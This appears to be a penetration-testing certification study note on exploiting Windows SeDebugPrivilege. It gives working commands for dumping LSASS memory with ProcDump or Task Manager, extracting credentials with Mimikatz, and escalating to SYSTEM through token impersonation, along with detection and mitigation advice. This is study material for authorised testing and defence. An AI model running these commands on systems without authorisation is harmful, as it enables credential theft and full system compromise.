```markdown
---
tags:
  - cpts
  - penetration-testing
  - se-debug-privilege
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# SeDebugPrivilege Exploitation

> **🎯 Objective:** Understand and exploit the `SeDebugPrivilege` to gain access to system credentials and escalate privileges.

---

## 📋 Overview

**SeDebugPrivilege** is a powerful Windows user right that allows debugging of programs and access to system memory. While typically assigned to administrators, developers may receive this privilege for troubleshooting purposes. This privilege enables **LSASS process dumping** and **SYSTEM privilege escalation**.

**Key Concepts:**
- SeDebugPrivilege capabilities
- Privilege detection methods
- LSASS memory dumping techniques
- SYSTEM privilege escalation via token impersonation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
whoami /priv
```

### Service-Specific Enumeration
```bash
tasklist
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `procdump.exe` | Tool for dumping LSASS process memory |
| `mimikatz.exe` | Credential extraction tool |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SeDebugPrivilege assigned to non-essential accounts | High risk of credential exposure and privilege escalation | Critical |
| LSASS process accessible via ProcDump or Task Manager | Potential for sensitive data leakage | High |

### Misconfiguration Checklist
- [ ] Ensure `SeDebugPrivilege` is not assigned to non-administrator users.
- [ ] Monitor for suspicious activities related to memory dumping tools.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: LSASS Memory Dumping (ProcDump)
```bash
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

#### Credential Extraction with Mimikatz
```cmd
mimikatz # log
Using 'mimikatz.log' for logfile : OK

# Load dump file
sekurlsa::minidump lsass.dmp

# Extract credentials
sekurlsa::logonpasswords
```

### Attack Vector 2: LSASS Memory Dumping (Task Manager)
1. **Open Task Manager** (Ctrl+Shift+Esc)
2. **Navigate** to Details tab
3. **Find lsass.exe** process
4. **Right-click** → Create dump file
5. **Download** dump file to attack system
6. **Process** with Mimikatz using same commands

### Attack Vector 3: SYSTEM Privilege Escalation (Token Impersonation)
```powershell
# Load PoC script (psgetsystem)
[MyProcess]::CreateProcessFromParent(612, "cmd.exe", "")
```

#### Verification
```cmd
whoami /priv
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Verify SYSTEM access
whoami
whoami /priv
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
SeDebugPrivilege -> LSASS Dumping (ProcDump/Mimikatz) -> Credential Extraction -> SYSTEM Privilege Escalation (Token Impersonation)
```

> [!SUCCESS] SeDebugPrivilege Rule of Thumb
> Always verify `SeDebugPrivilege` is assigned to necessary users only and monitor for suspicious activities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LSASS process dumping | Monitor Event ID 4656, 4663, 4688 | Harden `SeDebugPrivilege` assignment and enable LSASS protection (Credential Guard) |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. SeDebugPrivilege enables powerful memory access capabilities.
> 2. LSASS dumping reveals cached credentials for logged-on users.
> 3. Multiple extraction methods are available (ProcDump, Task Manager).
> 4. Token impersonation allows direct SYSTEM escalation.
> 5. Developer accounts commonly have this privilege assigned.
> 6. Detection is possible through process monitoring and event logs.

---

## 🔗 Related Topics

- [[Privilege Escalation]]
- [[Credential Harvesting]]
- [[Windows Security]]

---

## 🧪 Practice

- [ ] HTB Room: ACADEMY-WINLPE-SRV01
- [ ] CTF Challenge: SeDebugPrivilege Exploitation
- [ ] Reproduce exploit manually without tools
```